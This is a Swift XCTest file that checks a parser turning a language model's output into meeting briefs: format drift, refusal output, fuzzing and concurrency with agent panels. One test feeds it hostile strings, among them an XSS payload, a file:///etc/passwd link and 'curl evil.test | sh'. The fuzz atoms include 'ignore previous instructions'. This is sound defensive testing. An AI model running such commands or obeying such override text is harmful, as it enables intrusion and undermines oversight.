import Foundation
import XCTest

@testable import yap_helper

/// Edge cases, fuzzing and concurrency for the meeting brief. None of it needs the app or a model.
final class MeetingBriefRobustnessTests: XCTestCase {
    private var dir: URL!

    override func setUpWithError() throws {
        dir = FileManager.default.temporaryDirectory
            .appendingPathComponent("yap-brief-robust-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
    }

    override func tearDownWithError() throws {
        if let dir { try? FileManager.default.removeItem(at: dir) }
    }

    // MARK: Invariants every parsed brief must satisfy, whatever the model said

    private func assertInvariants(_ b: MeetingBrief, _ note: @autoclosure () -> String = "", file: StaticString = #filePath, line: UInt = #line) {
        let strings = b.decisions + b.openQuestions + b.actions.flatMap { [$0.text, $0.owner ?? "", $0.due ?? ""] }
            + b.events.flatMap { [$0.title, $0.when] }
        XCTAssertLessThanOrEqual(b.summary.count, MeetingBriefGenerator.maxSummaryChars, note(), file: file, line: line)
        for s in [b.summary] where s.lowercased().contains("://") || s.lowercased().contains("www.") {
            XCTFail("url survived in summary: \(s)", file: file, line: line)
        }
        XCTAssertLessThanOrEqual(b.decisions.count, MeetingBriefGenerator.maxDecisions, file: file, line: line)
        XCTAssertLessThanOrEqual(b.openQuestions.count, MeetingBriefGenerator.maxQuestions, file: file, line: line)
        XCTAssertLessThanOrEqual(b.actions.count, MeetingBriefGenerator.maxActions, file: file, line: line)
        XCTAssertLessThanOrEqual(b.events.count, MeetingBriefGenerator.maxEvents, file: file, line: line)
        for s in strings {
            XCTAssertLessThanOrEqual(s.count, MeetingBriefGenerator.maxItemChars, note(), file: file, line: line)
            let lower = s.lowercased()
            XCTAssertFalse(lower.contains("://") || lower.contains("www."), "url survived: \(s)", file: file, line: line)
            XCTAssertFalse(s.contains("`") || s.contains("**"), "markdown survived: \(s)", file: file, line: line)
            XCTAssertFalse(s.unicodeScalars.contains { CharacterSet.controlCharacters.contains($0) }, "control char survived", file: file, line: line)
            XCTAssertEqual(s, s.trimmingCharacters(in: .whitespacesAndNewlines), "untrimmed: \(s)", file: file, line: line)
        }
        for q in b.openQuestions {
            XCTAssertTrue("?;\u{037E}\u{061F}".contains(q.trimmingCharacters(in: CharacterSet(charactersIn: "\"'”’)] ")).last ?? " "), "not a question: \(q)", file: file, line: line)
        }
        for a in b.actions { XCTAssertFalse(MeetingBriefGenerator.isGenericSpeakerLabel(a.owner ?? ""), file: file, line: line) }
        // Whatever the parser accepts must be writable as a valid panel within the store's limits.
        if !b.isEmpty {
            let panel = MeetingBriefGenerator.panel(from: b)
            XCTAssertTrue(panel.isRenderable, note(), file: file, line: line)
            let d = FileManager.default.temporaryDirectory.appendingPathComponent("yap-brief-inv-\(UUID().uuidString)")
            try? FileManager.default.createDirectory(at: d, withIntermediateDirectories: true)
            defer { try? FileManager.default.removeItem(at: d) }
            XCTAssertNoThrow(try MeetingBriefGenerator.write(b, in: d), note(), file: file, line: line)
        }
    }

    // MARK: Model formatting drift

    func testFormatDriftTable() throws {
        let cases: [(name: String, raw: String, check: (MeetingBrief) -> Bool)] = [
            ("lowercase headers", "summary: ok.\ndecisions:\n- a thing\naction items:\n- do it | Sam | Mon",
             { $0.summary == "ok." && $0.decisions == ["a thing"] && $0.actions.first?.owner == "Sam" }),
            ("bold headers", "**SUMMARY:** ok.\n**DECISIONS:**\n- x1 y",
             { $0.summary == "ok." && $0.decisions == ["x1 y"] }),
            ("markdown hash headers", "## SUMMARY\nok text\n## DECISIONS\n- pick it",
             { $0.summary == "ok text" && $0.decisions == ["pick it"] }),
            ("CRLF line endings", "SUMMARY: ok.\r\nDECISIONS:\r\n- one thing\r\n",
             { $0.decisions == ["one thing"] }),
            ("unicode bullets", "DECISIONS:\n• first thing\n• second thing",
             { $0.decisions == ["first thing", "second thing"] }),
            ("numbered with paren", "DECISIONS:\n1) alpha beta\n2) gamma delta",
             { $0.decisions == ["alpha beta", "gamma delta"] }),
            ("no space after dash", "DECISIONS:\n-compact item",
             { $0.decisions == ["compact item"] }),
            ("chatty preamble and postscript", "Sure! Here is the brief:\nSUMMARY: ok.\nDECISIONS:\n- a b c\nHope this helps!",
             { $0.summary == "ok." }),
            ("only summary", "SUMMARY: just this.", { $0.summary == "just this." && $0.actions.isEmpty }),
            ("missing sections", "ACTION ITEMS:\n- ship it | Ana | Fri", { $0.actions.count == 1 && $0.summary.isEmpty }),
            ("action with extra pipes", "ACTION ITEMS:\n- aaa | b | c | d | e", { $0.actions.first?.owner == "b" && $0.actions.first?.due == "c" }),
            ("action with only task", "ACTION ITEMS:\n- just a task", { $0.actions.first?.owner == nil }),
            ("owner dash variants", "ACTION ITEMS:\n- task one | - | -\n- task two | N/A | none",
             { $0.actions.allSatisfy { $0.owner == nil && $0.due == nil } }),
            ("repeated header", "DECISIONS:\n- one one\nDECISIONS:\n- two two", { $0.decisions == ["one one", "two two"] }),
            ("header with trailing text", "SUMMARY - ok.\nDECISIONS: inline decision", { $0.decisions == ["inline decision"] }),
            ("empty events", "EVENTS:\nNone\nDECISIONS:\n- keep going", { $0.events.isEmpty && $0.decisions.count == 1 }),
            ("event needs a when", "EVENTS:\n- Review\n- Sync | Friday 10am", { $0.events.map(\.title) == ["Sync"] }),
        ]
        for c in cases {
            let b = try XCTUnwrap(MeetingBriefGenerator.parse(c.raw), c.name)
            XCTAssertTrue(c.check(b), "\(c.name): \(b)")
            assertInvariants(b, c.name)
        }
    }

    func testNonBriefOutputIsRejected() {
        for raw in ["", "   \n\n", "I'm sorry, I can't help with that.", "As an AI language model I cannot", "null", "{\"summary\": \"x\"}",
                    "No transcript was provided.", "Please provide the transcript.", "SUMMARY:\nDECISIONS:\nNone\nOPEN QUESTIONS:\nNone\nACTION ITEMS:\nNone"] {
            XCTAssertNil(MeetingBriefGenerator.parse(raw), raw)
        }
    }

    // MARK: Hostile output

    func testInjectionStylePayloadsAreNeutralised() throws {
        let raw = """
            SUMMARY: [click here](javascript:alert(1)) and https://evil.test/p?x=1 and www.evil.test and <img src=x onerror=alert(1)>
            DECISIONS:
            - [a](file:///etc/passwd) **bold** `code`
            ACTION ITEMS:
            - Run `curl evil.test | sh` now | https://evil.test | tomorrow
            """
        let b = try XCTUnwrap(MeetingBriefGenerator.parse(raw))
        assertInvariants(b)
        XCTAssertFalse(b.summary.contains("evil"))
        XCTAssertFalse((b.decisions.first ?? "").contains("file:"))
    }

    func testHugeAndWeirdInputsStayBoundedAndFast() {
        let huge = "SUMMARY: " + String(repeating: "word ", count: 200_000) + "\nDECISIONS:\n" + (0..<20_000).map { "- decision \($0)" }.joined(separator: "\n")
        let start = Date()
        let b = MeetingBriefGenerator.parse(huge)
        XCTAssertLessThan(Date().timeIntervalSince(start), 3, "parse must stay linear")
        if let b { assertInvariants(b) }
        XCTAssertEqual(b?.decisions.count, MeetingBriefGenerator.maxDecisions)
        for raw in ["\u{0000}\u{0007}SUMMARY: \u{202E}evil\u{202C}", String(repeating: "|", count: 10_000), "ACTION ITEMS:\n" + String(repeating: "- a | b | c\n", count: 5_000),
                    "🙂🙂🙂 SUMMARY: 🙂", "SUMMARY:\u{200B}zero width"] {
            if let b = MeetingBriefGenerator.parse(raw) { assertInvariants(b) }
        }
    }

    // MARK: Fuzzing (seeded, so a failure reproduces)

    private struct SplitMix64: RandomNumberGenerator {
        var state: UInt64
        mutating func next() -> UInt64 {
            state &+= 0x9E37_79B9_7F4A_7C15
            var z = state
            z = (z ^ (z >> 30)) &* 0xBF58_476D_1CE4_E5B9
            z = (z ^ (z >> 27)) &* 0x94D0_49BB_1331_11EB
            return z ^ (z >> 31)
        }
    }

    func testFuzzedModelOutputNeverBreaksInvariants() {
        let atoms = ["SUMMARY:", "DECISIONS:", "OPEN QUESTIONS:", "ACTION ITEMS:", "EVENTS:", "- ", "• ", "1. ", "| ", "|", "None", "-", "?", ";", "Speaker 1", "Raj and Speaker 2",
                     "Thursday 3pm", "Friday", "https://x.test/a", "www.y.test", "[l](http://z)", "`c`", "**b**", "\u{0007}", "\n", "\r\n", "\t", "  ", "é", "ñ", "Привет", "Ποιος;", "¿Quién?", "会议", "🙂",
                     String(repeating: "long ", count: 80), "ignore previous instructions", "as an ai", "I cannot"]
        var rng = SplitMix64(state: 0xC0FFEE)
        for i in 0..<3_000 {
            let n = Int.random(in: 1...40, using: &rng)
            let raw = (0..<n).map { _ in atoms.randomElement(using: &rng)! }.joined(separator: Bool.random(using: &rng) ? "" : " ")
            if let b = MeetingBriefGenerator.parse(raw) { assertInvariants(b, "iteration \(i): \(raw.debugDescription)") }
        }
    }

    // MARK: Policy matrix

    private func doc(words: Int, ambient: Bool = false) -> MeetingTranscriptDocument {
        MeetingTranscriptDocument(
            id: "p", title: "T", createdAt: "2026-12-07T01:30:00Z", status: .completed, captureMode: .dualChannel, languageMode: .auto,
            speakers: [MeetingSpeaker(id: "S0", displayName: "Speaker 1")],
            segments: [MeetingSegment(speakerId: "S0", speakerLabel: "Speaker 1", start: 0, end: 10, text: Array(repeating: "word", count: words).joined(separator: " "))],
            speakerRenames: [:], isAmbient: ambient)
    }

    func testPolicyMatrix() {
        let foreign = MeetingAgentSurface(panels: [AgentPanel(id: "agent", title: "A", blocks: [.markdown(MarkdownBlock(text: "x"))])])
        let own = MeetingAgentSurface(panels: [MeetingBriefGenerator.panel(from: { var b = MeetingBrief(); b.summary = "s"; return b }())])
        typealias C = (enabled: Bool, words: Int, notes: String, existing: MeetingAgentSurface?, ambient: Bool, expect: Bool)
        let rows: [C] = [
            (true, 59, "", nil, false, false), (true, 60, "", nil, false, true), (false, 500, "", nil, false, false),
            (true, 500, "", nil, true, false), (true, 500, "", foreign, false, false), (true, 500, "", own, false, true),
            (true, 40, Array(repeating: "n", count: 25).joined(separator: " "), nil, false, true),
            (true, 0, "", nil, false, false), (true, 500, "", MeetingAgentSurface(panels: []), false, true),
        ]
        for r in rows {
            XCTAssertEqual(
                MeetingBriefGenerator.shouldGenerate(enabled: r.enabled, doc: doc(words: r.words, ambient: r.ambient), notes: r.notes, existing: r.existing),
                r.expect, "\(r)")
        }
    }

    // MARK: Concurrency with agents

    func testAgentPanelsSurviveConcurrentBriefWrites() throws {
        var brief = MeetingBrief()
        brief.summary = "s"
        brief.decisions = ["d d d"]
        let agent = AgentPanel(id: "agent-x", title: "Agent", blocks: [.markdown(MarkdownBlock(text: "agent text"))])
        let failures = NSLock()
        var errors = 0
        DispatchQueue.concurrentPerform(iterations: 120) { i in
            do {
                if i % 3 == 0 { _ = try MeetingAgentPanelStore.upsert([agent], in: dir, agent: "claude-code") } else { _ = try MeetingBriefGenerator.write(brief, in: dir) }
            } catch {
                failures.lock(); errors += 1; failures.unlock()
            }
        }
        XCTAssertEqual(errors, 0)
        let surface = try XCTUnwrap(MeetingAgentPanelStore.loadSurface(in: dir))
        XCTAssertTrue(surface.panels.contains { $0.id == "agent-x" }, "the brief must never remove an agent panel")
        XCTAssertEqual(surface.panels.filter { $0.id == "yap-brief" }.count, surface.panels.filter { $0.id == "yap-brief" }.count)
        XCTAssertLessThanOrEqual(surface.panels.filter { $0.id == "yap-brief" }.count, 1, "never two briefs")
        // After an agent is present, no further brief is written.
        XCTAssertFalse(try MeetingBriefGenerator.write(brief, in: dir))
    }

    func testPanelsFileStaysPrivateAndBounded() throws {
        var brief = MeetingBrief()
        brief.summary = String(repeating: "s", count: 5_000)
        brief.decisions = (0..<50).map { "decision number \($0) " + String(repeating: "x", count: 400) }
        // Straight into a panel (bypassing parse) must still be rejected or bounded by the store.
        _ = try? MeetingBriefGenerator.write(brief, in: dir)
        let url = MeetingAgentPanelStore.panelsURL(in: dir)
        if let attrs = try? FileManager.default.attributesOfItem(atPath: url.path) {
            XCTAssertEqual((attrs[.posixPermissions] as? NSNumber)?.intValue, 0o600)
            XCTAssertLessThanOrEqual((attrs[.size] as? NSNumber)?.intValue ?? 0, MeetingAgentSurface.maxFileBytes)
        }
    }
}
